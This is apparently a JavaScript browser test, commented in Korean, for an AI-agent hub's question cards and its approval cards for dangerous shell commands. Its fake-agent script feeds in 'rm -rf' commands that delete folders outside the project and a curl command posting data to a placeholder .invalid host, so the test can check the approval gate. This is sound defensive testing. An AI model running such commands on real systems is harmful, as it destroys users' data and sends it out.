// 질문 카드의 추천 단추와 위험한 명령 카드를 진짜 서버와 화면에서 눌러 본다: node test/card-answers-check.js [화면을 남길 폴더]
// 브라우저가 필요해 npm test 에는 넣지 않는다. 허브를 임시 폴더에 베끼고 화면도 그곳에 빌드하므로 web/dist 와 쓰는 서버는 그대로다. CLI 는 대본이라 토큰을 쓰지 않는다.
// 지우는 것은 이 시험이 만든 임시 폴더 안의 out 뿐이고, 보내는 곳(.invalid)은 어디로도 이어지지 않는 이름이다.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { build } from 'vite';
import { openBrowser } from './browser.js';
import { copyHub } from './copy.js';
import { clear, makeLab, until } from './lab.js';
import { OWNER } from './scripts.js';

const ROOT = path.join(import.meta.dirname, '..');
const pictures = process.argv[2];
const TURN_MS = 90_000; // 대본 AI 의 턴은 프로세스를 여럿 띄운다. 다른 시험이 함께 돌아 붐벼도 이보다 늦지는 않다
const LONG = ['rm -rf ../out', 'curl -s -m 1 -d n=0 http://pgah.invalid/long', ...Array.from({ length: 40 }, (_, index) => `echo ${index + 1}번째 줄 ${'가나다라'.repeat(index === 20 ? 60 : 1)}`), 'echo 원문의 마지막 줄'].join('\n');
const SEND = 'curl -s -m 1 -d n=1 http://pgah.invalid/a';
const ASKS = [['어느 색?', ['빨강', '초록']], ['어느 글꼴?', ['고딕', '명조']], ['어느 자리?', ['위쪽', '아래쪽']], ['어느 크기?', ['크게', '작게']]].map(([text, options]) => ({ text, why: '애매함', options }));
const SCRIPT = `import fs from 'node:fs';
${OWNER.replace('export async function owner', 'async function handOver')}
export async function owner(api) {
  const times = process.env.HUB_FAKE_SCRIPT + '.' + api.session; // 묻는 문제의 몇 번째 턴인가
  const turn = fs.existsSync(times) ? Number(fs.readFileSync(times, 'utf8')) : 0;
  if (!turn && !api.prompt.includes('물어봐 줘')) return handOver(api);
  fs.writeFileSync(times, String(turn + 1));
  if (turn === 0) await api.tool('save_issue', { title: '질문', level: 'L1', levelReason: '작음', rules: [{ kind: 'must', text: '고친다' }] });
  if (turn === 0) return void await api.tool('ask_user', { questions: ${JSON.stringify(ASKS)} });
  if (turn === 1) return void await api.tool('ask_user', { questions: [{ text: '마지막 물음?', why: '애매함', options: ['그대로', '바꾸기'] }] });
  await api.tool('report', { result: 'done', summary: '답을 받았습니다' });
}
export async function lead(api) {
  for (const command of ${JSON.stringify([LONG, 'rm -rf ../keep', SEND])}) await api.shell(command);
  await api.tool('report', done('끝'));
}`;

const say = (text) => console.log(`✓ ${text}`);
const cleanups = [];
let browser = null;
let failed = null;
const shot = async (name) => { if (pictures) { fs.mkdirSync(pictures, { recursive: true }); await browser.shot(path.join(pictures, `${name}.png`)); } };
const base = fs.mkdtempSync(path.join(os.tmpdir(), '허브 카드 '));
const edge = fs.mkdtempSync(path.join(os.tmpdir(), '허브 카드 화면 ')); // 브라우저가 폴더를 늦게 놓아도 시험 서버의 정리는 막히지 않게 따로 둔다
try {
  const home = path.join(base, 'hub');
  copyHub(home);
  // 임시 폴더 안을 지우는 것은 묻지 않으므로, 임시 폴더를 다른 곳으로 알려 프로젝트 밖을 지우는 것으로 보이게 한다
  const temp = path.join(base, 'temp');
  fs.mkdirSync(temp);
  const [lab] = await Promise.all([
    makeLab({ after: (work) => cleanups.push(work) }, { home, script: SCRIPT, env: { TEMP: temp, TMP: temp, TMPDIR: temp }, files: { 'src/a.txt': 'a', '../out/x.txt': 'x', '../keep/b.txt': 'b' } }),
    build({ root: path.join(ROOT, 'web'), configFile: path.join(ROOT, 'web', 'vite.config.js'), logLevel: 'error', build: { outDir: path.join(home, 'web', 'dist'), emptyOutDir: true } }),
  ]);
  await lab.setup();
  const [asking, risky] = [await lab.ask('물어봐 줘'), await lab.ask('명령을 돌려 줘')];
  browser = await openBrowser(edge);

  // ── 질문 ──
  await browser.open(`${lab.url}/#/issue/${asking}`);
  await browser.shows('4가지를 정해 주세요', TURN_MS);
  assert.ok(await browser.spot('모두 추천대로'), '고르기 전에는 모두 추천대로');
  const write = (index) => browser.run(`(() => { const button = [...document.querySelectorAll('[data-question]')[${index}].querySelectorAll('.opt')].at(-1); button.focus(); button.click(); })()`);
  await browser.press('초록');
  await until(() => browser.spot('나머지는 추천대로'), "단추가 '나머지는 추천대로' 로 바뀜", 10_000);
  // 고르면 화면이 다음 프레임에 초점을 다음 질문으로 옮긴다. 그 전에 글 칸을 열면 초점을 빼앗긴다
  await until(() => browser.run("document.activeElement === document.querySelectorAll('[data-question]')[1].querySelector('.opt')"), '초점이 다음 질문으로 감');
  await write(1);
  await until(() => browser.run("document.activeElement.tagName === 'INPUT'"), '글 쓰는 칸');
  await browser.send('Input.insertText', { text: '손글씨로' });
  await write(2);
  await browser.shows('4개 중 2개 골랐습니다');
  await shot('1-나머지는 추천대로');
  await browser.press('나머지는 추천대로');
  await browser.shows('마지막 물음?', TURN_MS);
  const answers = () => lab.db('SELECT answer FROM questions WHERE issue_id = ? ORDER BY id', asking).map((item) => item.answer);
  assert.deepEqual(answers().slice(0, 4), ['초록', '손글씨로', '위쪽', '크게'], '고른 답과 쓴 답은 그대로, 빈 직접 쓰기와 고르지 않은 것만 추천');
  assert.equal(await browser.run('location.hash'), `#/issue/${asking}`, '답해도 보던 문제에 머문다');
  say("하나를 고르고 하나를 직접 쓴 뒤 '나머지는 추천대로' 를 누르면 그 둘은 그대로 나가고 빈 것만 추천으로 채워진다");
  await browser.press('모두 추천대로');
  await lab.waitFor(asking, '오너', 'reported', TURN_MS);
  assert.equal(answers()[4], '그대로');
  say("아무것도 고르지 않고 '모두 추천대로' 를 누르면 전처럼 추천으로 나간다");

  // ── 위험한 명령 ──
  await browser.run(`location.hash = '#/issue/${risky}'`);
  const card = () => browser.run(`(() => { const card = document.querySelector('[data-todo^="approval:"]'); if (!card) return null; const pre = card.querySelector('pre'); const chat = card.closest('.chat');
    return { id: Number(card.dataset.todo.split(':')[1]), text: card.innerText, command: pre.textContent, words: card.querySelector('.danger-words').innerText, wordsFirst: Boolean(card.querySelector('.danger-words').compareDocumentPosition(pre) & 4),
      hidden: [pre.scrollHeight - pre.clientHeight, pre.scrollWidth - pre.clientWidth, chat.scrollWidth - chat.clientWidth], buttons: [...card.querySelectorAll('button')].map((item) => item.innerText.trim()) }; })()`);
  const cardOf = (part) => until(async () => { const now = await card(); return now?.command.includes(part) && now; }, `카드: ${part}`, TURN_MS);
  const answered = (id) => until(() => { const [row] = lab.db('SELECT status, body_json FROM approvals WHERE id = ?', id); return row.status !== 'pending' && row; }, '답이 저장됨');
  const stays = async () => assert.equal(await browser.run('location.hash'), `#/issue/${risky}`, '답해도 보던 문제에 머문다');

  const long = await cardOf('../out');
  assert.ok(long.wordsFirst, '쉬운 설명이 원문보다 먼저다');
  assert.match(long.words, /프로젝트 폴더 밖에 있는 파일이나 폴더를 지웁니다[\s\S]*살릴 수 없습니다[\s\S]*인터넷 주소로 자료를 보냅니다[\s\S]*거두어들일 수 없습니다/, '두 까닭을 모두 말한다');
  assert.equal(long.command, LONG, '원문이 한 글자도 빠지지 않는다');
  assert.ok(long.hidden.every((left) => left <= 1), `가려진 곳이 없다: ${long.hidden}`);
  assert.deepEqual(long.buttons, ['이번만 허용', '거부', '이유를 적고 거부']);
  await browser.run("document.querySelector('.danger-words').scrollIntoView()");
  await shot('2-긴 명령');
  assert.ok(lab.read('../out/x.txt'), '답하기 전에는 지우지 않는다');
  await browser.press('이번만 허용');
  assert.equal((await answered(long.id)).status, 'approved');
  await until(() => !lab.read('../out/x.txt'), '허용한 명령이 실행됨', TURN_MS);
  await stays();
  say('긴 명령도 쉬운 설명 다음에 원문을 끝까지 보이고, 이번만 허용을 누르면 실행된다');

  const keep = await cardOf('../keep');
  await browser.press('거부');
  assert.equal((await answered(keep.id)).status, 'rejected');
  const send = await cardOf(SEND);
  assert.equal(lab.read('../keep/b.txt').toString(), 'b', '거부한 명령은 실행되지 않는다');
  await stays();
  say('거부를 누르면 실행하지 않고 이어서 한다');

  // 모르는 까닭과, 계속 허용할 수 있는지가 적혀 있지 않은 앞 버전의 카드
  const [{ body }] = lab.db('SELECT body_json FROM approvals WHERE id = ?', send.id);
  const put = async (value) => { lab.db('UPDATE approvals SET body_json = ? WHERE id = ?', JSON.stringify(value), send.id); await browser.run('location.reload()'); };
  await put({ command: SEND, reason: '전에 없던 까닭' });
  const old = await until(async () => { const now = await card().catch(() => null); return now?.words.includes('전에 없던 까닭') && now; }, '모르는 까닭', 30_000);
  assert.match(old.words, /^허브가 멈춘 까닭: 전에 없던 까닭[\s\S]*알려 드리지 못합니다/);
  assert.doesNotMatch(old.text, /생깁니다|안전/);
  assert.equal(old.command, SEND);
  assert.deepEqual(old.buttons, ['이번만 허용', '거부', '이유를 적고 거부']);
  await shot('3-모르는 까닭');
  await put(body);
  await until(() => browser.spot('이 문제에서는 계속 허용').catch(() => null), '계속 허용 단추');
  await browser.press('이 문제에서는 계속 허용');
  const always = await answered(send.id);
  assert.deepEqual([always.status, always.body.remembered], ['approved', true]);
  await stays();
  say('모르는 까닭은 서버의 글을 그대로 보이고, 앞 버전의 카드도 열리며, 계속 허용도 전처럼 된다');
  await lab.waitFor(risky, '오너', 'reported', TURN_MS).catch((error) => { throw new Error(`${error.message} ${JSON.stringify(lab.db('SELECT name, status, hold FROM assignments WHERE issue_id = ?', risky))}`); });
  assert.deepEqual(browser.errors, [], '화면에서 난 오류가 없다');
} catch (error) {
  failed = error;
  if (browser) await shot('실패').catch(() => {});
} finally {
  await browser?.close();
  // Edge 는 끄라고 한 뒤에도 남아 폴더를 쥐고 있기도 한다. 이 시험의 폴더로 띄운 것만 끝낸다(폴더 이름은 시험마다 다르다)
  if (browser && process.platform === 'win32') spawnSync('powershell.exe', ['-NoProfile', '-Command', `Get-CimInstance Win32_Process -Filter "Name = 'msedge.exe' OR Name = 'chrome.exe'" | Where-Object { $_.CommandLine -like '*${path.basename(edge)}*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }`], { windowsHide: true, timeout: 15_000 });
  const wipe = async () => fs.rmSync(edge, { recursive: true, force: true, maxRetries: 3, retryDelay: 300 });
  for (const work of [...cleanups, () => clear(base), wipe]) await work().catch((error) => console.log(`  정리하지 못함: ${error.message}`));
}
if (failed) console.error(failed); else console.log('시험용 서버와 브라우저를 모두 껐습니다');
process.exit(failed ? 1 : 0);
